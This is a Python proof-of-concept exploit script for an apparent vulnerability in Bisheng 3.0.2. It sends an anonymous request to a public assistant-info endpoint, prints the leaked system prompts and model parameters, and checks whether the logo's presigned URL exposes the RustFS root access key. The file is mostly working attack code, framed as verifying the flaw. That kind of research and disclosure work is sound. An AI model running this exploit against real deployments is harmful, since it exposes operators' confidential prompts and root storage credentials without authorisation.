# -*- coding: utf-8 -*-
"""exp_v5_info_leak.py -- vuln-5: anonymous information disclosure (system prompt + model parameters + RustFS root AK)
=====================================================================
Location: bisheng/public_endpoints/api/endpoints/assistant.py:22  GET /api/v3/assistant/info/{id}
          bisheng/api/services/assistant.py:get_assistant_info()
Issue: the public /api/v3 route has no authentication whatsoever, and PublishedAssistantService.get_info
       returns the complete assistant record (including system_prompt / prompt / model_name / temperature /
       max_token) and converts the logo into a presigned URL (bisheng/common/services/base.py:
       get_logo_share_link_async -> minio get_share_link -> presigned_get_object, 7-day validity,
       signed with the root AK).
Verdict criteria:
  1) an anonymous GET /api/v3/assistant/info/{id} returns 200
  2) the response contains system_prompt / prompt / model parameters
  3) the logo field holds a presigned URL whose X-Amz-Credential is rustfsadmin (the root account)
"""
import json
import re
import sys

from exp_common import API_V3, api_get, banner, ensure_service, verdict

ASSISTANT_ID = "0f95440431774f24a978a19eaaccda74"  # local demo application guest_exec_demo (user_id=1)


def main():
    banner("Bisheng 3.0.2 vulnerability #5: anonymous information disclosure (system prompt + model parameters + RustFS root AK)")
    print("Location: GET /api/v3/assistant/info/{id} (public_endpoints/api/endpoints/assistant.py:22)")
    if not ensure_service():
        sys.exit("[!] target bisheng service is unavailable")

    code, data = api_get("/assistant/info/" + ASSISTANT_ID, token=None, base=API_V3)
    print("[1] anonymous request /api/v3/assistant/info/%s -> HTTP %s" % (ASSISTANT_ID, code))

    ok_status = code == 200 and isinstance(data, dict) and data.get("status_code") == 200
    info = data.get("data") if isinstance(data, dict) else None
    logo_url = ""
    if isinstance(info, dict):
        print("    id=%s name=%r user_id=%s model_name=%s temperature=%s max_token=%s"
              % (info.get("id"), info.get("name"), info.get("user_id"),
                 info.get("model_name"), info.get("temperature"), info.get("max_token")))
        print("    system_prompt:", repr(info.get("system_prompt"))[:120])
        print("    prompt:", repr(info.get("prompt"))[:120])
        logo_url = info.get("logo") or ""
        print("    logo:", logo_url[:160])

    leak_fields = ok_status and info and ("system_prompt" in info or "prompt" in info)
    model_params = ok_status and info and all(k in info for k in ("model_name", "temperature", "max_token"))
    cred_match = re.search(r"X-Amz-Credential=rustfsadmin", logo_url)
    rustfs_root_ak = ok_status and bool(cred_match)

    results = {
        "anonymous access to /api/v3/assistant/info returns 200": ok_status,
        "system prompt leaked (system_prompt/prompt)": leak_fields,
        "model parameters leaked (model_name/temperature/max_token)": model_params,
        "logo presigned URL exposes the RustFS root AK (rustfsadmin)": rustfs_root_ak,
    }
    print()
    print("[!] full presigned URL: ", logo_url)
    verdict(results)


if __name__ == "__main__":
    main()
